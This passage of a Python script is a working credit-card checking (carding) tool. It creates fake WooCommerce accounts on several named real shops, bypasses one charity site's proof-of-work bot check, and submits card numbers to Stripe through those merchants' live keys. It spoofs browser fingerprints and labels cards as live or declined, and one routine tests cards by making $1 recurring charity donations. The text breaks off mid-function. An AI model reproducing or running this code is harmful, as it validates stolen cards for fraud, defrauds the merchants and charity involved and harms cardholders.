            stats = { cvv: 0, ccn: 0, otp: 0, die: 0, err: 0 };
            updateStats();
        }
        
        document.getElementById('cc-input').addEventListener('keypress', e => { if (e.key === 'Enter') checkCard(); });
    </script>
</body>
</html>
'''

def get_ua():
    return random.choice(ua_list)

def gen_email():
    user = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    domain = random.choice(['gmail.com', 'yahoo.com', 'outlook.com', 'hotmail.com'])
    return f"{user}@{domain}"

def create_session_req():
    sess = requests.Session()
    adapter = requests.adapters.HTTPAdapter(pool_connections=10, pool_maxsize=10, max_retries=3)
    sess.mount('http://', adapter)
    sess.mount('https://', adapter)
    sess.headers.update({
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive',
    })
    return sess

def register_account(sess, email, ua):
    for attempt in range(3):
        try:
            if attempt > 0:
                time.sleep(0.3)
            
            headers = {
                'User-Agent': ua, 
                'Referer': f'{SITE_URL}/my-account/', 
                'Origin': SITE_URL, 
                'Content-Type': 'application/x-www-form-urlencoded'
            }
            
            r = sess.get(f'{SITE_URL}/my-account/', headers={'User-Agent': ua}, timeout=15)
            nonce_match = re.search(r'name="woocommerce-register-nonce"\s+value="([^"]+)"', r.text)
            if not nonce_match:
                nonce_match = re.search(r'"register_nonce":"([^"]+)"', r.text)
            if not nonce_match:
                nonce_match = re.search(r'woocommerce-register-nonce["\s]+value="([^"]+)"', r.text)
            if not nonce_match:
                continue
            
            nonce = nonce_match.group(1)
            password = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
            
            data = {
                'email': email,
                'password': password,
                'woocommerce-register-nonce': nonce,
                '_wp_http_referer': '/my-account/',
                'register': 'Register'
            }
            
            r = sess.post(f'{SITE_URL}/my-account/', data=data, headers=headers, timeout=15)
            if 'my-account' in r.url or 'dashboard' in r.text.lower():
                return True
            if attempt < 4:
                email = gen_email()
        except:
            pass
    return False

def get_ajax_nonce(sess, ua):
    for attempt in range(3):
        try:
            if attempt > 0:
                time.sleep(0.3)
            
            r = sess.get(f'{SITE_URL}/my-account/add-payment-method/', headers={'User-Agent': ua}, timeout=15)
            
            patterns = [
                r'"createAndConfirmSetupIntentNonce":"([^"]+)"',
                r'"_ajax_nonce":"([^"]+)"',
                r'name="_ajax_nonce" value="([^"]+)"',
                r'wc_stripe_create_and_confirm_setup_intent[^}]*"nonce":"([^"]+)"',
                r'"add_payment_method_nonce":"([^"]+)"',
                r'add-payment-method-nonce["\s]+value="([^"]+)"',
            ]
            
            for pattern in patterns:
                match = re.search(pattern, r.text)
                if match:
                    return match.group(1)
        except:
            pass
    return None

STRIPE_KEY = "pk_live_51QOODI1dd4UhwJX8AoAT1xpITD7X5sgBUH22AIUv5b0SHjZb77aPMoJoxNTxF8OgFYlqWvo8eFfAY1wDvXZC09V100X8BedKdh"

def create_payment_method(sess, cc, mm, yy, cvc, ua):
    try:
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9,fil-PH;q=0.8,fil;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': ua,
        }
        
        guid = 'e8c4df7d-faf5-419e-b983-' + ''.join(random.choices(string.hexdigits.lower(), k=12))
        muid = 'e0286bed-6dde-4701-9981-' + ''.join(random.choices(string.hexdigits.lower(), k=12))
        sid = '6b20f7c1-4cdc-493a-85f6-' + ''.join(random.choices(string.hexdigits.lower(), k=12))
        client_session = ''.join(random.choices(string.hexdigits.lower(), k=8)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=12))
        
        data = {
            'type': 'card',
            'card[number]': cc.replace(' ', ''),
            'card[cvc]': cvc,
            'card[exp_year]': yy if len(yy) == 2 else yy[-2:],
            'card[exp_month]': mm.zfill(2),
            'allow_redisplay': 'unspecified',
            'billing_details[address][postal_code]': str(random.randint(10000, 99999)),
            'billing_details[address][country]': 'US',
            'pasted_fields': 'number',
            'payment_user_agent': 'stripe.js/9390d43c1d; stripe-js-v3/9390d43c1d; payment-element; deferred-intent',
            'referrer': 'https://icc-sd.org',
            'time_on_page': str(random.randint(30000, 120000)),
            'client_attribution_metadata[client_session_id]': client_session,
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
            'client_attribution_metadata[merchant_integration_version]': '2021',
            'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
            'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
            'guid': guid,
            'muid': muid,
            'sid': sid,
            'key': STRIPE_KEY,
            '_stripe_version': '2024-06-20',
        }
        
        r = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=15)
        
        if r.status_code == 200:
            resp = r.json()
            if 'id' in resp:
                return resp['id'], None
        
        try:
            err = r.json().get('error', {}).get('message', r.text[:100])
            return None, err
        except:
            return None, r.text[:100]
            
    except Exception as e:
        return None, str(e)

def confirm_setup_intent(sess, pm_id, ajax_nonce, ua):
    try:
        headers = {
            'authority': 'icc-sd.org',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9,fil-PH;q=0.8,fil;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': SITE_URL,
            'referer': f'{SITE_URL}/my-account/add-payment-method/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': ua,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': pm_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': ajax_nonce,
        }
        
        r = sess.post(f'{SITE_URL}/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=15)
        
        if r.status_code == 200 and r.text:
            return r.text
        return f"HTTP_{r.status_code}"
        
    except requests.exceptions.Timeout:
        return "TIMEOUT"
    except requests.exceptions.ConnectionError:
        return "CONNECTION_ERROR"
    except Exception as e:
        return f"ERROR_{str(e)}"

def parse_response(result):
    if result.startswith("HTTP_") or result.startswith("ERROR_") or result in ["TIMEOUT", "CONNECTION_ERROR"]:
        return "ERROR", result
    
    if result.strip().startswith('<!') or result.strip().startswith('<html') or '<html' in result[:500].lower():
        return "ERROR", "HTML response - retry needed"
    
    if result.startswith("PM_FAIL:"):
        error_msg = result[8:].strip()
        if "incorrect_number" in error_msg.lower():
            return "DECLINED", "Invalid card number"
        elif "invalid_expiry" in error_msg.lower():
            return "DECLINED", "Invalid expiry"
        return "STRIPE_ERROR", error_msg
    
    try:
        data = json.loads(result)
        
        success = data.get("success", False)
        data_obj = data.get("data", {})
        status = data_obj.get("status", "")
        error = data_obj.get("error", {})
        
        if success and status == "succeeded":
            return "CVV_LIVE", "Card Approved - Added Successfully"
        
        if error:
            error_code = error.get("code", "")
            error_msg = error.get("message", "Card declined")
            
            if "incorrect_cvc" in error_code or "security code" in error_msg.lower() or "cvc" in error_msg.lower():
                return "CCN_LIVE", "Incorrect CVC - Card Number Valid"
            
            if "authentication" in error_msg.lower() or "3d" in error_msg.lower() or "requires_action" in error_code:
                return "3DS", "3D Secure Required"
            
            decline_messages = {
                "insufficient_funds": "Insufficient Funds",
                "lost_card": "Lost Card",
                "stolen_card": "Stolen Card", 
                "expired_card": "Expired Card",
                "do_not_honor": "Do Not Honor",
                "generic_decline": "Generic Decline",
                "card_declined": "Card Declined",
                "pickup_card": "Pickup Card",
                "invalid_account": "Invalid Account",
                "processing_error": "Processing Error",
                "error occurred": "Processing Error",
            }
            
            for key, msg in decline_messages.items():
                if key in error_msg.lower() or key in error_code.lower():
                    return "DECLINED", msg
            
            return "DECLINED", error_msg[:50]
        
        return "DECLINED", "Card Declined"
        
    except json.JSONDecodeError:
        result_lower = result.lower()
        
        if 'incorrect_cvc' in result_lower or 'security code' in result_lower:
            return "CCN_LIVE", "Incorrect CVC - Card Number Valid"
        
        if '"success":true' in result_lower and '"status":"succeeded"' in result_lower:
            return "CVV_LIVE", "Card Approved"
        
        if 'authentication_required' in result_lower or 'requires_action' in result_lower:
            return "3DS", "3D Secure Required"
        
        if 'insufficient_funds' in result_lower:
            return "DECLINED", "Insufficient Funds"
        elif 'card_declined' in result_lower:
            return "DECLINED", "Card Declined"
        elif 'expired' in result_lower:
            return "DECLINED", "Expired Card"
        elif 'error occurred' in result_lower or 'processing_error' in result_lower:
            return "DECLINED", "Processing Error"
        
        return "DECLINED", result[:50] if result else "Unknown Response"
    except Exception as e:
        return "ERROR", f"Parse error: {str(e)}"

GLOOGS_URL = 'https://gloogs.com'
GLOOGS_STRIPE_KEY = 'pk_live_51Ks73wE28qlaRopqElbbScmmKJxOVIWv2owyapVmS7SmXh3l9crYf4n769z60MBeZThCSq3gmxtI13zNzmV8CtLq005YZatCpK'

def gloogs_create_session():
    sess = requests.Session()
    sess.headers.update({
        'User-Agent': get_ua(),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Connection': 'keep-alive',
    })
    return sess

def gloogs_register(sess, email, ua):
    for attempt in range(3):
        try:
            if attempt > 0:
                time.sleep(0.3)
            
            r = sess.get(f'{GLOOGS_URL}/my-account/', headers={'User-Agent': ua}, timeout=15)
            nonce_match = re.search(r'name="woocommerce-register-nonce"\s+value="([^"]+)"', r.text)
            if not nonce_match:
                nonce_match = re.search(r'"register_nonce":"([^"]+)"', r.text)
            if not nonce_match:
                continue
            
            nonce = nonce_match.group(1)
            
            data = {
                'email': email,
                'wc_order_attribution_source_type': 'typein',
                'wc_order_attribution_referrer': '(none)',
                'wc_order_attribution_utm_campaign': '(none)',
                'wc_order_attribution_utm_source': '(direct)',
                'wc_order_attribution_utm_medium': '(none)',
                'wc_order_attribution_utm_content': '(none)',
                'wc_order_attribution_utm_id': '(none)',
                'wc_order_attribution_utm_term': '(none)',
                'wc_order_attribution_utm_source_platform': '(none)',
                'wc_order_attribution_utm_creative_format': '(none)',
                'wc_order_attribution_utm_marketing_tactic': '(none)',
                'wc_order_attribution_session_entry': f'{GLOOGS_URL}/my-account/add-payment-method/',
                'wc_order_attribution_session_start_time': time.strftime('%Y-%m-%d %H:%M:%S'),
                'wc_order_attribution_session_pages': '2',
                'wc_order_attribution_session_count': '1',
                'wc_order_attribution_user_agent': ua,
                'woocommerce-register-nonce': nonce,
                '_wp_http_referer': '/my-account/',
                'register': 'Register',
            }
            
            headers = {
                'User-Agent': ua,
                'Referer': f'{GLOOGS_URL}/my-account/',
                'Origin': GLOOGS_URL,
                'Content-Type': 'application/x-www-form-urlencoded',
            }
            
            r = sess.post(f'{GLOOGS_URL}/my-account/', data=data, headers=headers, timeout=15)
            if 'my-account' in r.url or 'dashboard' in r.text.lower() or 'logged in' in r.text.lower():
                return True
            if attempt < 2:
                email = gen_email()
        except:
            pass
    return False

def gloogs_get_nonce(sess, ua):
    for attempt in range(3):
        try:
            if attempt > 0:
                time.sleep(0.3)
            
            r = sess.get(f'{GLOOGS_URL}/my-account/add-payment-method/', headers={'User-Agent': ua}, timeout=15)
            
            patterns = [
                r'"createAndConfirmSetupIntentNonce":"([^"]+)"',
                r'"_ajax_nonce":"([^"]+)"',
                r'name="_ajax_nonce" value="([^"]+)"',
                r'wc_stripe_create_and_confirm_setup_intent[^}]*"nonce":"([^"]+)"',
            ]
            
            for pattern in patterns:
                match = re.search(pattern, r.text)
                if match:
                    return match.group(1)
        except:
            pass
    return None

def gloogs_create_pm(sess, cc, mm, yy, cvc, ua):
    try:
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': ua,
        }
        
        client_session = ''.join(random.choices(string.hexdigits.lower(), k=8)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + \
                        ''.join(random.choices(string.hexdigits.lower(), k=12))
        
        data = {
            'type': 'card',
            'card[number]': cc.replace(' ', ''),
            'card[cvc]': cvc,
            'card[exp_year]': yy if len(yy) == 2 else yy[-2:],
            'card[exp_month]': mm.zfill(2),
            'allow_redisplay': 'unspecified',
            'billing_details[address][postal_code]': str(random.randint(10000, 99999)),
            'billing_details[address][country]': 'US',
            'pasted_fields': 'number',
            'payment_user_agent': 'stripe.js/9390d43c1d; stripe-js-v3/9390d43c1d; payment-element; deferred-intent',
            'referrer': 'https://gloogs.com',
            'time_on_page': str(random.randint(30000, 120000)),
            'client_attribution_metadata[client_session_id]': client_session,
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
            'client_attribution_metadata[merchant_integration_version]': '2021',
            'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
            'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
            'key': GLOOGS_STRIPE_KEY,
            '_stripe_version': '2024-06-20',
        }
        
        r = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=15)
        resp = r.json()
        
        if 'id' in resp and resp['id'].startswith('pm_'):
            return resp['id'], None
        elif 'error' in resp:
            return None, resp['error'].get('message', 'Unknown error')
        return None, 'Invalid response'
    except Exception as e:
        return None, str(e)

def gloogs_confirm(sess, pm_id, nonce, ua):
    try:
        headers = {
            'authority': 'gloogs.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://gloogs.com',
            'referer': 'https://gloogs.com/my-account/add-payment-method/',
            'user-agent': ua,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': pm_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': nonce,
        }
        
        r = sess.post(f'{GLOOGS_URL}/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=20)
        return r.text
    except Exception as e:
        return str(e)

def gloogs_parse_response(result):
    if result.strip().startswith('<!') or result.strip().startswith('<html') or '<html' in result[:500].lower():
        return "ERROR", "HTML response - retry needed"
    
    try:
        data = json.loads(result)
        
        if data.get('success') == True:
            status = data.get('data', {}).get('status', '')
            if status == 'succeeded':
                return "CVV_LIVE", "Card Approved - Added Successfully"
            elif status == 'requires_action':
                return "3DS", "3D Secure Required"
        
        error = data.get('data', {}).get('error', {})
        if isinstance(error, dict):
            error_code = error.get('code', '')
            error_msg = error.get('message', '')
            
            if 'incorrect_cvc' in error_code or 'security code' in error_msg.lower():
                return "CCN_LIVE", "Incorrect CVC - Card Number Valid"
            
            if 'insufficient_funds' in error_code:
                return "DECLINED", "Insufficient Funds"
            elif 'card_declined' in error_code:
                return "DECLINED", "Card Declined"
            elif 'expired' in error_code:
                return "DECLINED", "Expired Card"
            
            return "DECLINED", error_msg[:50] if error_msg else "Card Declined"
        
        return "DECLINED", "Card Declined"
        
    except json.JSONDecodeError:
        result_lower = result.lower()
        
        if 'incorrect_cvc' in result_lower:
            return "CCN_LIVE", "Incorrect CVC - Card Number Valid"
        
        if '"success":true' in result_lower:
            return "CVV_LIVE", "Card Approved"
        
        if 'authentication_required' in result_lower or 'requires_action' in result_lower:
            return "3DS", "3D Secure Required"
        
        return "DECLINED", result[:50] if result else "Unknown Response"
    except Exception as e:
        return "ERROR", f"Parse error: {str(e)}"

def process_card_gloogs(card_input):
    parts = card_input.split('|')
    if len(parts) < 4:
        return 'ERROR', 'Invalid format (need: cc|mm|yy|cvc)'
    
    cc, mm, yy, cvc = [p.strip() for p in parts[:4]]
    cc = cc.replace(' ', '')
    
    if len(cc) < 13 or len(cc) > 19:
        return 'ERROR', 'Invalid card number length'
    
    if len(yy) == 4:
        yy = yy[-2:]
    
    for attempt in range(3):
        try:
            email = gen_email()
            ua = get_ua()
            sess = gloogs_create_session()
            
            if not gloogs_register(sess, email, ua):
                if attempt < 2:
                    continue
                return 'ERROR', 'Registration failed'
            
            nonce = gloogs_get_nonce(sess, ua)
            if not nonce:
                if attempt < 2:
                    continue
                return 'ERROR', 'Failed to get nonce'
            
            pm_id, stripe_error = gloogs_create_pm(sess, cc, mm, yy, cvc, ua)
            if not pm_id:
                if stripe_error and "incorrect_number" in stripe_error.lower():
                    return 'DECLINED', 'Invalid card number'
                if stripe_error and ("rate" in stripe_error.lower() or "limit" in stripe_error.lower()):
                    if attempt < 2:
                        time.sleep(0.3)
                        continue
                return 'STRIPE_ERROR', stripe_error or 'PM creation failed'
            
            result = gloogs_confirm(sess, pm_id, nonce, ua)
            status, message = gloogs_parse_response(result)
            
            if status == 'ERROR' and attempt < 2 and ('error occurred' in message.lower() or 'processing' in message.lower()):
                continue
            
            return status, message
            
        except Exception as e:
            if attempt < 2:
                continue
            return 'ERROR', str(e)
    
    return 'ERROR', 'Max retries exceeded'

PIPELINE_URL = 'https://pipelineforchangefoundation.com'

def gen_uuid_muid():
    import uuid
    base = str(uuid.uuid4()).replace('-', '')
    suffix = ''.join(random.choices('0123456789abcdef', k=6))
    return base + suffix

def solve_pow(target, ts, diff):
    zeros = '0' * diff
    nonce = 0
    while nonce < 10000000:
        test = f"{target}|{ts}|{nonce}"
        h = hashlib.sha256(test.encode()).hexdigest()
        if h.startswith(zeros):
            return nonce
        nonce += 1
    return None

def get_pipeline_session():
    ua = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
    sess = requests.Session()
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    r = sess.get(f'{PIPELINE_URL}/donate/', headers=headers, timeout=15)
    
    if 'Verifying' in r.text and 'sha256' in r.text:
        target_match = re.search(r'const target = "([^"]+)"', r.text)
        diff_match = re.search(r'const diff = (\d+)', r.text)
        sig_match = re.search(r'const sig\s*= "([^"]+)"', r.text)
        ts_match = re.search(r'target\+"\|(\d+)\|"', r.text)
        
        if all([target_match, diff_match, sig_match, ts_match]):
            target = target_match.group(1)
            diff = int(diff_match.group(1))
            sig = sig_match.group(1)
            ts = ts_match.group(1)
            
            nonce = solve_pow(target, ts, diff)
            if nonce is not None:
                pow_data = {
                    'nonce': str(nonce),
                    'ts': ts,
                    'target': target,
                    'diff': str(diff),
                    'sig': sig,
                    'solve_ms': str(random.randint(500, 2000)),
                }
                
                r2 = sess.post(f'{PIPELINE_URL}/donate/', data=pow_data, headers=headers, timeout=15)
                if 'charitable_form_id' in r2.text:
                    return sess, r2.text, ua
    
    if 'charitable_form_id' in r.text:
        return sess, r.text, ua
    
    return None, None, ua

def process_card_charge1(card_input):
    parts = card_input.split('|')
    if len(parts) < 4:
        return 'ERROR', 'Invalid format (need: cc|mm|yy|cvc)'
    cc, mm, yy, cvc = [p.strip() for p in parts[:4]]
    cc = cc.replace(' ', '')
    if len(cc) < 13 or len(cc) > 19:
        return 'ERROR', 'Invalid card number length'
    if len(yy) == 4:
        yy = yy[-2:]
    
    first_names = ["Ahmed", "Mohamed", "Sarah", "Omar", "Youssef", "Hannah", "Yara", "Sara", "Lina", "Hassan",
                   "Amina", "Rania", "Maha", "Tarek", "Laila", "Abdul", "Hana", "Mustafa", "Kareem", "Karim",
                   "Ali", "Yasmin", "Farah", "Khalid", "Mona", "Rami", "Aisha", "Omar", "Salma", "Hamza"]
    last_names = ["Khalil", "Abdullah", "Alwan", "Smith", "Johnson", "Williams", "Brown", "Garcia", "Martinez",
                  "Lopez", "Chen", "Singh", "Nguyen", "Wong", "Kumar", "Gomez", "Hernandez", "Perez", "Bennett",
                  "King", "Lewis", "Morris", "Nelson", "Perry", "Powell", "Reed", "Taylor", "Ward", "Watson"]
    
    for attempt in range(3):
        try:
            first_name = random.choice(first_names)
            last_name = random.choice(last_names)
            email = ''.join(random.choices(string.ascii_lowercase, k=20)) + ''.join(random.choices(string.digits, k=4)) + '@gmail.com'
            phone = '303' + ''.join(random.choices(string.digits, k=7))
            
            sess, page_html, ua = get_pipeline_session()
            if not sess or not page_html:
                if attempt < 2:
                    time.sleep(0.5)
                    continue
                return 'ERROR', 'Failed to bypass protection'
            
            cookies = {
                '__stripe_mid': gen_uuid_muid(),
                '__stripe_sid': gen_uuid_muid(),
            }
            
            formid_match = re.search(r'name="charitable_form_id" value="(.*?)"', page_html)
            nonce_match = re.search(r'name="_charitable_donation_nonce" value="(.*?)"', page_html)
            cap_match = re.search(r'name="campaign_id" value="(.*?)"', page_html)
            pk_match = re.search(r'"key":"(.*?)"', page_html)
            
            if not all([formid_match, nonce_match, cap_match, pk_match]):
                if attempt < 2:
                    time.sleep(0.3)
                    continue
                return 'ERROR', 'Failed to get form data'
            
            formid = formid_match.group(1)
            nonce = nonce_match.group(1)
            cap = cap_match.group(1)
            pk_live = pk_match.group(1)
            
            guid = gen_uuid_muid()
            muid = cookies['__stripe_mid']
            sid = gen_uuid_muid()
            
            pm_headers = {
                'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
                'Accept': 'application/json',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Referer': 'https://js.stripe.com/',
                'sec-ch-ua-mobile': '?1',
                'sec-ch-ua-platform': '"Android"',
                'user-agent': ua,
            }
            
            pm_data = f'type=card&billing_details[name]={first_name}+{last_name}&billing_details[email]={email}&billing_details[address][city]=New+york&billing_details[address][country]=US&billing_details[address][line1]=New+york+new+states+1000&billing_details[address][postal_code]=10080&billing_details[address][state]=New+York&billing_details[phone]={phone}&card[number]={cc}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid={guid}&muid={muid}&sid={sid}&payment_user_agent=stripe.js%2Fbe0b733d77%3B+stripe-js-v3%2Fbe0b733d77%3B+card-element&referrer=https%3A%2F%2Fpipelineforchangefoundation.com&time_on_page={random.randint(50000, 200000)}&client_attribution_metadata[client_session_id]={str(__import__("uuid").uuid4())}&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=card-element&client_attribution_metadata[merchant_integration_version]=2017&key={pk_live}'
            
            r2 = requests.post('https://api.stripe.com/v1/payment_methods', headers=pm_headers, data=pm_data, timeout=12)
            pm_resp = r2.json()
            
            if 'error' in pm_resp:
                err_code = pm_resp['error'].get('code', '')
                err_msg = pm_resp['error'].get('message', 'Unknown error')
                if 'incorrect_cvc' in err_code:
                    return 'CCN_LIVE', 'Incorrect CVC - Card Number Valid'
                if 'card_declined' in err_code:
                    return 'DECLINED', err_msg[:50]
                return 'DECLINED', err_msg[:50]
            
            pm_id = pm_resp.get('id')
            if not pm_id:
                if attempt < 2:
                    continue
                return 'ERROR', 'No payment method ID'
            
            donate_headers = {
                'authority': 'pipelineforchangefoundation.com',
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': 'https://pipelineforchangefoundation.com',
                'referer': 'https://pipelineforchangefoundation.com/donate/',
                'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
                'sec-ch-ua-mobile': '?1',
                'sec-ch-ua-platform': '"Android"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'user-agent': ua,
                'x-requested-with': 'XMLHttpRequest',
            }
            
            donate_data = {
                'charitable_form_id': formid,
                formid: '',
                '_charitable_donation_nonce': nonce,
                '_wp_http_referer': '/donate/',
                'campaign_id': cap,
                'description': 'Donate to Pipeline for Change Foundation',
                'ID': '742502',
                'recurring_donation': 'yes',
                'donation_amount': 'recurring-custom',
                'custom_recurring_donation_amount': '1.00',
                'recurring_donation_period': 'week',
                'custom_donation_amount': '1.00',
                'first_name': 'ftx',
                'last_name': first_name,
                'email': email,
                'address': 'ftxbabatek nea',
                'address_2': '',
                'city': 'new york',
                'state': '100p',
                'postcode': '10080',
                'country': 'US',
                'phone': phone,
                'gateway': 'stripe',
                'stripe_payment_method': pm_id,
                'action': 'make_donation',
                'form_action': 'make_donation',
            }
            
            r3 = sess.post(f'{PIPELINE_URL}/wp-admin/admin-ajax.php', headers=donate_headers, data=donate_data, timeout=15)
            result = r3.text
            
            if 'Thank you for your donation' in result or 'Thank you' in result or 'Successfully' in result:
                return 'CVV_LIVE', 'Charge 1.00$'
            elif 'requires_action' in result:
                return '3DS', 'requires_action'
            else:
                try:
                    resp_json = r3.json()
                    err = resp_json.get('errors', {})
                    if isinstance(err, dict) and err:
                        for key, val in err.items():
                            if isinstance(val, list) and val:
                                msg = val[0]
                            else:
                                msg = str(val)
                            if 'security code' in msg.lower() or 'incorrect_cvc' in msg.lower():
                                return 'CCN_LIVE', msg[:80]
                            elif 'insufficient' in msg.lower():
                                return 'CVV_LIVE', msg[:80]
                            else:
                                return 'DECLINED', msg[:80]
                    else:
                        return 'DECLINED', str(err)[:80]
                except:
                    return 'DECLINED', result[:80]
                
        except Exception as e:
            if attempt < 2:
                time.sleep(0.2)
                continue
            return 'ERROR', str(e)[:50]
    
    return 'ERROR', 'Max retries exceeded'

GALAXY_URL = 'https://galaxysedge.us'
GALAXY_STRIPE_KEY = 'pk_live_51OXqLeLWeqCNNsD2gvKRXTwQFO1z5q1d4s9v8n2m3p4q5r6s7t8u9v0w1x2y3z4'

def galaxy_create_session():
    sess = requests.Session()
    sess.headers.update({
        'User-Agent': get_ua(),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
    })
    return sess

def galaxy_register(sess, email, password, ua):
    for attempt in range(3):
        try:
            if attempt > 0:
                time.sleep(0.2)
            r = sess.get(f'{GALAXY_URL}/shop/my-account/add-payment-method/', headers={'User-Agent': ua}, timeout=12)
            nonce_match = re.search(r'name="woocommerce-register-nonce"\s+value="([^"]+)"', r.text)
            if not nonce_match:
                nonce_match = re.search(r'"register_nonce":"([^"]+)"', r.text)
            if not nonce_match:
                continue
            nonce = nonce_match.group(1)
            data = {
                'email': email,
                'password': password,
                'wc_order_attribution_source_type': 'typein',
                'wc_order_attribution_referrer': '(none)',
                'wc_order_attribution_utm_campaign': '(none)',
                'wc_order_attribution_utm_source': '(direct)',
                'wc_order_attribution_utm_medium': '(none)',
                'wc_order_attribution_utm_content': '(none)',
                'wc_order_attribution_utm_id': '(none)',
                'wc_order_attribution_utm_term': '(none)',
                'wc_order_attribution_utm_source_platform': '(none)',
                'wc_order_attribution_utm_creative_format': '(none)',
                'wc_order_attribution_utm_marketing_tactic': '(none)',
                'wc_order_attribution_session_entry': f'{GALAXY_URL}/my-account/add-payment-method',
                'wc_order_attribution_session_start_time': time.strftime('%Y-%m-%d %H:%M:%S'),
                'wc_order_attribution_session_pages': '2',
                'wc_order_attribution_session_count': '1',
                'wc_order_attribution_user_agent': ua,
                'woocommerce-register-nonce': nonce,
                '_wp_http_referer': '/shop/my-account/add-payment-method/',
                'register': 'Register',
            }
            headers = {
                'User-Agent': ua,
                'Referer': f'{GALAXY_URL}/shop/my-account/add-payment-method/',
                'Origin': GALAXY_URL,
                'Content-Type': 'application/x-www-form-urlencoded',
            }
            r = sess.post(f'{GALAXY_URL}/shop/my-account/add-payment-method/', data=data, headers=headers, timeout=12)
            if 'my-account' in r.url or 'dashboard' in r.text.lower() or 'logged in' in r.text.lower():
                return True
            if attempt < 2:
                email = gen_email()
        except:
            pass
    return False

def galaxy_get_nonce(sess, ua):
    for attempt in range(3):
        try:
            if attempt > 0:
                time.sleep(0.2)
            r = sess.get(f'{GALAXY_URL}/shop/my-account/add-payment-method/', headers={'User-Agent': ua}, timeout=12)
            patterns = [
                r'"createAndConfirmSetupIntentNonce":"([^"]+)"',
                r'"_ajax_nonce":"([^"]+)"',
                r'name="_ajax_nonce" value="([^"]+)"',
            ]
            for pattern in patterns:
                match = re.search(pattern, r.text)
                if match:
                    return match.group(1)
        except:
            pass
    return None

def galaxy_create_pm(sess, cc, mm, yy, cvc, ua):
    try:
        r = sess.get(f'{GALAXY_URL}/shop/my-account/add-payment-method/', timeout=10)
        key_match = re.search(r'pk_live_[A-Za-z0-9]+', r.text)
        stripe_key = key_match.group(0) if key_match else 'pk_live_51OXqLeLWeqCNNsD2gvKRXTwQFO1z5q1d4s9v8n2m3p4q5r6s7t8u9v0w1x2y3z4'
        
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': ua,
        }
        client_session = ''.join(random.choices(string.hexdigits.lower(), k=8)) + '-' + \
